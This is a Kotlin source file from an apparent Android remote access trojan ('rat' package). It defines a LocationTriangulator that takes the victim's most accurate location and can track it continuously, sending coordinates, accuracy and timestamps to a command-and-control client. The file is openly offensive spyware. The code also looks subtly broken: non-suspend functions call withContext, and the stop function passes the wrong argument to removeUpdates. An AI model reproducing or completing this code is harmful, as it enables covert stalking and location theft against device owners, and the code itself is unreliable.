package com.cyberneurova.rat.utils

import android.Manifest
import android.content.Context
import android.content.pm.PackageManager
import android.location.Location
import android.location.LocationListener
import android.location.LocationManager
import android.os.Bundle
import android.os.Looper
import com.cyberneurova.rat.core.C2Client
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.withContext
import org.json.JSONObject

object LocationTriangulator {

    private var locationManager: LocationManager? = null

    /**
     * Requests a single high-accuracy location fix and sends it to C2.
     * Combines GPS, Network, and Passive providers.
     */
    fun getLocationOnce(context: Context, c2Client: C2Client) {
        withContext(Dispatchers.IO) {
            try {
                locationManager = context.getSystemService(Context.LOCATION_SERVICE) as LocationManager
                
                // Check permissions
                if (context.checkSelfPermission(Manifest.permission.ACCESS_FINE_LOCATION) != PackageManager.PERMISSION_GRANTED) {
                    c2Client.sendData(JSONObject().put("type", "location_error").put("msg", "Permission Denied"))
                    return@withContext
                }

                val bestLocation = getBestLocation()
                
                if (bestLocation != null) {
                    val payload = JSONObject().apply {
                        put("type", "location_update")
                        put("lat", bestLocation.latitude)
                        put("lng", bestLocation.longitude)
                        put("accuracy", bestLocation.accuracy)
                        put("provider", bestLocation.provider)
                        put("timestamp", bestLocation.time)
                    }
                    c2Client.sendData(payload)
                } else {
                    c2Client.sendData(JSONObject().put("type", "location_error").put("msg", "No Location Fix"))
                }
            } catch (e: Exception) {
                c2Client.sendData(JSONObject().put("type", "location_error").put("msg", e.message))
            }
        }
    }

    private fun getBestLocation(): Location? {
        val locations = mutableMapOf<String, Location>()
        
        // Get last known locations from all enabled providers
        val providers = locationManager?.getProviders(true) ?: return null
        
        for (provider in providers) {
            try {
                val location = locationManager?.getLastKnownLocation(provider)
                if (location != null) {
                    locations[provider] = location
                }
            } catch (e: SecurityException) {
                continue
            }
        }

        // Return the most accurate location available
        return locations.values.minByOrNull { it.accuracy }
    }

    /**
     * Starts continuous location tracking.
     */
    fun startContinuousTracking(context: Context, c2Client: C2Client) {
        withContext(Dispatchers.Main) {
            try {
                val lm = context.getSystemService(Context.LOCATION_SERVICE) as LocationManager
                
                if (context.checkSelfPermission(Manifest.permission.ACCESS_FINE_LOCATION) == PackageManager.PERMISSION_GRANTED) {
                    
                    val listener = LocationListener { location ->
                        val payload = JSONObject().apply {
                            put("type", "location_live")
                            put("lat", location.latitude)
                            put("lng", location.longitude)
                            put("accuracy", location.accuracy)
                        }
                        c2Client.sendData(payload)
                    }

                    // Request updates for GPS and Network
                    lm.requestLocationUpdates(LocationManager.GPS_PROVIDER, 5000L, 10f, listener, Looper.getMainLooper())
                    lm.requestLocationUpdates(LocationManager.NETWORK_PROVIDER, 5000L, 10f, listener, Looper.getMainLooper())
                }
            } catch (e: Exception) {
                e.printStackTrace()
            }
        }
    }

    fun stopContinuousTracking(context: Context) {
        try {
            val lm = context.getSystemService(Context.LOCATION_SERVICE) as LocationManager
            lm.removeUpdates(lm.getProviders(true).firstOrNull() ?: "")
        } catch (e: Exception) {
            // Ignore
        }
    }
}
